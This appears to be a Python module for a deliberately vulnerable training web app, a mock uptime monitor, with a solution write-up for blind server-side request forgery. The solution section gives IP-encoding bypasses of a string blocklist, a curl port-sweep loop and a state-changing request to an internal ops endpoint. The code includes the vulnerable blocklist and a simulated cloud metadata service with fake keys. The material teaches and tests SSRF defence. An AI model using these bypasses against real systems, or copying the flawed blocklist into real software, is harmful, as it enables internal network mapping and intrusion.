"""Sentrywatch - uptime and latency monitoring."""

import core
from core import esc, html_resp, json_resp, redirect, now, ago

KEY = "sentrywatch"
NAME = "Sentrywatch"
PORT = 8306
THEME = "sentry"
SERVER = "Caddy"
TAGLINE = "uptime monitoring - blind SSRF with a status-code oracle"
COOKIE = "sw_token"

SOLUTION = {
    "title": "The monitor's blocklist matches the text you typed, not the address you "
             "reach - and the check result is a working port scanner.",
    "severity": "high",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": "https://infosecwriteups.com/i-studied-100-ssrf-reports-and-heres-what-"
              "i-learned-1654c72ee2df",
    "accounts": [("ops@northwind-robotics.test", "Owner (you)")],
    "root_cause":
        "<p>Two separate mistakes stack up here.</p>"
        "<p>The blocklist is a list of <em>strings</em>. It rejects "
        "<code>127.0.0.1</code>, <code>localhost</code>, <code>::1</code> and hosts "
        "starting <code>10.</code> or <code>192.168.</code>, which covers every spelling "
        "a developer types and none of the ones a resolver also accepts. "
        "<code>127.1</code>, <code>2130706433</code>, <code>0x7f000001</code>, "
        "<code>0177.0.0.1</code> and <code>[::ffff:7f00:1]</code> are all the loopback "
        "as far as the network stack is concerned and all invisible to a substring "
        "match.</p>"
        "<p>The second is what makes it useful. A monitoring product exists to tell you "
        "whether something answered and how fast - so it hands back a status code and a "
        "response time for a destination you chose. You never see a body, so this is "
        "blind, but blind with an oracle is enough to map a network: open ports answer, "
        "closed ports come back refused in a millisecond, and filtered ports sit there "
        "until the timeout.</p>",
    "code":
        "# apps/sentrywatch.py  ->  _denied()\n"
        "BLOCKED = (\"localhost\", \"127.0.0.1\", \"0.0.0.0\", \"::1\", \"metadata\",\n"
        "           \"169.254.169.254\", \"10.\", \"192.168.\", \"172.16.\", ...)\n"
        "\n"
        "def _denied(host):\n"
        "    h = host.strip().lower()\n"
        "    for bad in BLOCKED:                # <-- string comparison, before any\n"
        "        if h == bad or h.startswith(bad):   #     normalisation or lookup\n"
        "            return True\n"
        "    return False",
    "steps": [
        "Add a monitor pointing at a URL you control and hit <b>Check now</b>. The "
        "result is a status code and a response time - no body, ever. Blind, but it "
        "answers instantly and you can run it as often as you like.",
        "Try the obvious internal targets. <code>http://127.0.0.1/</code>, "
        "<code>http://localhost/</code>, <code>http://10.6.0.31:8080/</code> - all "
        "refused with <i>destination not permitted</i>. The block happens before any "
        "request, so it is a check on what you typed.",
        "Rewrite the same address. <code>http://127.1/</code> is accepted. So are "
        "<code>http://2130706433/</code>, <code>http://0x7f000001/</code>, "
        "<code>http://0177.0.0.1/</code> and <code>http://[::ffff:7f00:1]/</code>. One "
        "of those returning a status code where the plain form was refused is the whole "
        "finding.",
        "Now scan. Feed the same host with a port list and read the three outcomes "
        "apart: a status code means something is listening, <i>connection refused</i> in "
        "single-digit milliseconds means nothing is, and a check that runs to the "
        "timeout means something is filtering. Sweep the private ranges in their "
        "hex form - <code>http://0xa06001f:8080/</code> is 10.6.0.31.",
        "You will find an ops console on 10.6.0.31:8080 "
        "(<code>0xa06001f</code>), Elasticsearch on 10.6.0.44:9200 "
        "(<code>0xa06002c</code>) and Redis on 10.6.0.12:6379 "
        "(<code>0xa06000c</code>). You cannot read any of them, so stop trying to "
        "exfiltrate and start looking for something that <i>acts</i> on a GET.",
        "<code>http://0xa06001f:8080/ops/v1/maintenance/enable</code> returns 200. You "
        "cannot see the body - but re-probe "
        "<code>http://0xa06001f:8080/ops/v1/health</code> and it now answers "
        "<b>503</b> where it answered <b>200</b> a minute ago. That is a state change "
        "made through a channel you cannot read, confirmed through a channel that only "
        "returns three digits. Blind does not mean harmless.",
    ],
    "requests": [
        ("Refused - plain form",
         "GET /api/v2/checks/run?url=http://127.0.0.1/ HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8306\nCookie: sw_token=<session>"),
        ("Accepted - same address, different spelling",
         "GET /api/v2/checks/run?url=http://2130706433/ HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8306\nCookie: sw_token=<session>"),
        ("Port sweep",
         "for p in 22 80 3000 5000 6379 8080 8500 9090 9200 24220; do\n"
         "  echo -n \"$p \"; curl -s "
         "\"http://127.0.0.1.nip.io:8306/api/v2/checks/run?url=http://0xa06001f:$p/\" "
         "-b 'sw_token=<session>'; echo; done"),
        ("Health before",
         "curl -s 'http://127.0.0.1.nip.io:8306/api/v2/checks/run?url="
         "http://0xa06001f:8080/ops/v1/health' -b 'sw_token=<session>'"),
        ("The state change",
         "curl -s 'http://127.0.0.1.nip.io:8306/api/v2/checks/run?url="
         "http://0xa06001f:8080/ops/v1/maintenance/enable' -b 'sw_token=<session>'"),
        ("Health after - 503 confirms it landed",
         "curl -s 'http://127.0.0.1.nip.io:8306/api/v2/checks/run?url="
         "http://0xa06001f:8080/ops/v1/health' -b 'sw_token=<session>'"),
    ],
    "impact":
        "<p>A complete map of the internal network - which hosts exist, which ports are "
        "open, which are firewalled - built from a feature whose entire output is three "
        "digits and a millisecond count. On top of that, any internal endpoint that "
        "changes state on a GET is directly callable: here that is the ops console's "
        "maintenance switch, which takes the payments API offline for every customer.</p>"
        "<p>Worth saying plainly: reporting the DNS or HTTP pingback alone would have "
        "been closed as informative. The port map and the confirmed state change are "
        "what make it a finding.</p>",
    "fix":
        "<p>The patched build stops matching strings. It normalises the host, resolves "
        "it if it is a name, and refuses on the numeric range - so every spelling of "
        "127.0.0.1 fails the same check, and so does anything that resolves into a "
        "reserved range. The internal ops console still needs its own fix, because "
        "<code>GET /ops/v1/maintenance/enable</code> should never have been a GET.</p>",
}

_OPS = {"maintenance": False}


def _ops_service(path, headers, method):
    p = path.split("?")[0]
    if p == "/ops/v1/maintenance/enable":
        _OPS["maintenance"] = True
        return 200, "application/json", '{"maintenance":true,"changed_by":"ops-console"}'
    if p == "/ops/v1/maintenance/disable":
        _OPS["maintenance"] = False
        return 200, "application/json", '{"maintenance":false}'
    if p == "/ops/v1/health":
        if _OPS["maintenance"]:
            return 503, "application/json", '{"status":"maintenance"}'
        return 200, "application/json", '{"status":"ok","services":18}'
    if p == "/ops/v1/flags":
        return 200, "application/json", '{"payments.enabled":true,"beta.checkout":false}'
    if p == "/":
        return 200, "text/html", "<html><title>Northwind Ops</title><body>ops</body></html>"
    return 404, "application/json", '{"error":"not_found"}'


NET = {
    "hosts": {"ops.nw.internal": "10.6.0.31"},
    "services": {
        "10.6.0.31:8080": _ops_service,
        "10.6.0.44:9200": core.static_service({
            "/": '{"name":"nw-search-01","cluster_name":"northwind",'
                 '"version":{"number":"8.13.4"}}',
            "/_cat/indices": "green open orders  4 1 88214 0 141mb\n"
                             "green open customers 2 1 40118 0 62mb\n",
        }, not_found_body='{"error":{"type":"index_not_found_exception"}}'),
        "10.6.0.12:6379": core.static_service({}, not_found_body="-ERR unknown command"),
        "169.254.169.254:80": core.aws_imds("northwind-monitor", {
            "Code": "Success", "Type": "AWS-HMAC",
            "AccessKeyId": "ASIAEXAMPLE3TKPNXR84L",
            "SecretAccessKey": "0BvJmZ4pKdEy7WsUaH1iOjGn6QtRzXbYq2NfR8xL",
            "Token": "IQoJb3JpZ2luX2VjEIkaCWV1LXdlc3QtMiJIMEYCIQDn2XvKwRn",
            "Expiration": "2026-08-18T13:44:02Z"}, ""),
        "127.0.0.1:80": core.static_service(
            {"/": "<html><title>Sentrywatch edge</title><body>ok</body></html>"}),
    },
    # accepted, then silent: the timeout tells you something is filtering
    "blackhole": ["10.6.0.31:3306", "10.6.0.44:9300", "10.6.0.99:8080"],
}

BLOCKED = ("localhost", "127.0.0.1", "0.0.0.0", "::1", "[::1]", "metadata",
           "169.254.169.254", "instance-data",
           "10.", "192.168.", "172.16.", "172.17.", "172.18.", "172.19.",
           "172.20.", "172.21.", "172.22.", "172.23.", "172.24.", "172.25.",
           "172.26.", "172.27.", "172.28.", "172.29.", "172.30.", "172.31.")


def _denied(host):
    h = (host or "").strip().lower()
    for bad in BLOCKED:
        if h == bad or h.startswith(bad):
            return True
    return False


def run_check(url):
    scheme, host, port, path = core.split_url(url)
    if scheme not in ("http", "https"):
        return {"ok": False, "error": "only http and https monitors are supported"}

    if core.fixed(KEY):
        try:
            ip = core.canon_ip(host) or core.resolve(host, NET)
        except core.DNSError:
            return {"ok": False, "error": "hostname does not resolve"}
        if core.is_private(ip):
            return {"ok": False, "error": "destination not permitted"}
        f = core.vfetch(url, NET, timeout=6.0, source=NAME, pin=ip)
    else:
        # shipped build - the blocklist looks at the text, nothing else
        if _denied(host):
            return {"ok": False, "error": "destination not permitted"}
        f = core.vfetch(url, NET, timeout=6.0, source=NAME,
                        headers={"user-agent": "Sentrywatch/3 (+https://sentrywatch.io)"})

    ms = int(f.elapsed * 1000)
    if f.error:
        return {"ok": False, "state": "down", "reason": f.error, "detail": f.detail,
                "response_time_ms": ms}
    # a monitor reports whether it answered and how fast. never the body.
    return {"ok": True, "state": "up" if f.ok else "degraded", "status_code": f.status,
            "response_time_ms": ms, "content_length": len(f.body)}


def seed():
    t = now()
    return {
        "org": {"name": "Northwind Robotics", "plan": "Team"},
        "users": {"ops@northwind-robotics.test": {
            "id": "u_7741", "name": "Tomasz Kowalczyk",
            "email": "ops@northwind-robotics.test", "pw": core.PASSWORD,
            "role": "Owner", "joined": t - 380 * 86400}},
        "monitors": [
            {"id": "mon_a41c", "name": "Marketing site", "url": "https://www.google.com",
             "interval": 60, "state": "up", "ms": 118, "uptime": 99.98, "last": t - 44},
            {"id": "mon_bb20", "name": "Public API",
             "url": "https://api.northwind-robotics.test/v1/ping", "interval": 30,
             "state": "up", "ms": 64, "uptime": 99.91, "last": t - 19},
            {"id": "mon_c907", "name": "Partner webhook receiver",
             "url": "https://example.com/hooks", "interval": 300, "state": "degraded",
             "ms": 2840, "uptime": 97.40, "last": t - 210},
        ],
        "incidents": [
            ("Elevated latency on Public API", t - 3 * 86400, "resolved"),
            ("Partner webhook receiver timing out", t - 9 * 3600, "investigating"),
        ],
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


HEAD = """<style>
.sw-top{height:52px;display:flex;align-items:center;gap:20px;padding:0 22px;
 background:#161b22;border-bottom:1px solid var(--border)}
.sw-b{font-weight:700;letter-spacing:.06em;font-size:14px}
.sw-b i{color:#22c55e;font-style:normal}
.sw-top a{color:var(--muted);font-size:13px}
.sw-top a.on,.sw-top a:hover{color:var(--text);text-decoration:none}
.up{color:#22c55e}.down{color:#f85149}.deg{color:#d29922}
.bars{display:flex;gap:2px;height:22px;align-items:stretch}
.bars i{width:5px;border-radius:1px;background:#22c55e}
.bars i.d{background:#f85149}
.bars i.w{background:#d29922}
.sw-out{background:#010409;border:1px solid var(--border);border-radius:6px;
 padding:11px 13px;font-size:12px;white-space:pre-wrap;max-height:300px;overflow:auto}
</style>"""


def _shell(me, active, title, inner):
    nav = [("/", "Monitors"), ("/incidents", "Incidents"), ("/settings", "Settings")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\">" + l + "</a>" for h, l in nav)
    body = ("<div class=\"sw-top\"><span class=\"sw-b\"><i>&#9679;</i> SENTRYWATCH</span>"
            + links + "<div class=\"grow\"></div><span class=\"small\">"
            + esc(_db()["org"]["name"]) + "</span>"
            "<a class=\"small\" href=\"/logout\">Sign out</a></div>"
            "<div class=\"wrap\">" + inner + "</div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 20px\">"
            "<div class=\"sw-b\" style=\"font-size:20px\"><i>&#9679;</i> SENTRYWATCH</div>"
            "<div class=\"small\">Know before your customers do</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Email</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Sign in</button></form></div></div></div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


def handle(req):
    db, p = _db(), req.path

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("Those details did not match an account.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/api/v2/checks/run":
        return json_resp(run_check(req.q("url")))

    if p == "/monitors" and req.method == "POST":
        url = req.f("url", "").strip()
        if url:
            db["monitors"].append({"id": "mon_" + core.uid8()[:4],
                                   "name": req.f("name", "").strip() or "New monitor",
                                   "url": url, "interval": 60, "state": "unknown",
                                   "ms": 0, "uptime": 0.0, "last": 0})
        return redirect("/")

    if p == "/incidents":
        rows = "".join("<tr><td>" + esc(t) + "</td><td class=\"small\">" + ago(ts)
                       + "</td><td><span class=\"badge "
                       + ("ok" if s == "resolved" else "warn") + "\">" + esc(s)
                       + "</span></td></tr>" for t, ts, s in db["incidents"])
        inner = ("<h1>Incidents</h1><div class=\"card\"><table>"
                 "<tr><th>Summary</th><th>Opened</th><th>State</th></tr>"
                 + rows + "</table></div>")
        return _shell(me, "/incidents", "Incidents", inner)

    if p == "/settings":
        inner = ("<h1>Settings</h1><div class=\"card\"><div class=\"card-b\">"
                 "<div class=\"field\"><label>Organisation</label>"
                 "<input class=\"input\" value=\"" + esc(db["org"]["name"])
                 + "\" readonly></div>"
                 "<div class=\"field\"><label>Plan</label>"
                 "<input class=\"input\" value=\"" + esc(db["org"]["plan"])
                 + "\" readonly></div>"
                 "<div class=\"tiny\">Checks run from eu-west-2. Add "
                 "<span class=\"mono\">Sentrywatch/3</span> to your allowlist if you "
                 "filter by user agent.</div></div></div>")
        return _shell(me, "/settings", "Settings", inner)

    if p == "/":
        rows = []
        for m in db["monitors"]:
            cls = {"up": "up", "degraded": "deg"}.get(m["state"], "down")
            bars = "".join("<i class=\"" + ("w" if (i == 21 and m["state"] == "degraded")
                                            else "") + "\"></i>" for i in range(30))
            rows.append("<tr><td><b>" + esc(m["name"]) + "</b>"
                        "<div class=\"tiny mono\" style=\"word-break:break-all\">"
                        + esc(m["url"]) + "</div></td>"
                        "<td class=\"" + cls + "\">&#9679; " + esc(m["state"]) + "</td>"
                        "<td class=\"small\">" + str(m["ms"]) + " ms</td>"
                        "<td><div class=\"bars\">" + bars + "</div></td>"
                        "<td class=\"small\">" + (("%.2f%%" % m["uptime"])
                                                  if m["uptime"] else "-") + "</td>"
                        "<td class=\"right\"><button class=\"btn sm ghost\" "
                        "onclick=\"swrun(this,'" + esc(m["url"]).replace("'", "")
                        + "')\">Check now</button></td></tr>")
        inner = ("<h1>Monitors</h1>"
                 "<div class=\"card\"><table><tr><th>Monitor</th><th>State</th>"
                 "<th>Latency</th><th>Last 30</th><th>Uptime</th><th></th></tr>"
                 + "".join(rows) + "</table></div>"
                 "<div class=\"card\"><div class=\"card-h\">Add a monitor</div>"
                 "<div class=\"card-b\"><form method=\"post\" action=\"/monitors\" "
                 "class=\"grid g2\">"
                 "<div class=\"field\"><label>Name</label>"
                 "<input class=\"input\" name=\"name\"></div>"
                 "<div class=\"field\"><label>URL to check</label>"
                 "<input class=\"input mono\" name=\"url\" "
                 "placeholder=\"https://example.com/health\"></div>"
                 "<div><button class=\"btn\">Add monitor</button></div></form></div></div>"
                 "<div class=\"card\" id=\"o\" style=\"display:none\">"
                 "<div class=\"card-h\">Check result</div><div class=\"card-b\">"
                 "<div class=\"sw-out\" id=\"ob\"></div></div></div>"
                 "<script>function swrun(b,u){var o=document.getElementById('o'),"
                 "x=document.getElementById('ob');o.style.display='';"
                 "x.textContent='running...';b.disabled=true;"
                 "fetch('/api/v2/checks/run?url='+encodeURIComponent(u))"
                 ".then(function(r){return r.text()}).then(function(t){x.textContent=t;"
                 "b.disabled=false});}</script>")
        return _shell(me, "/", "Monitors", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
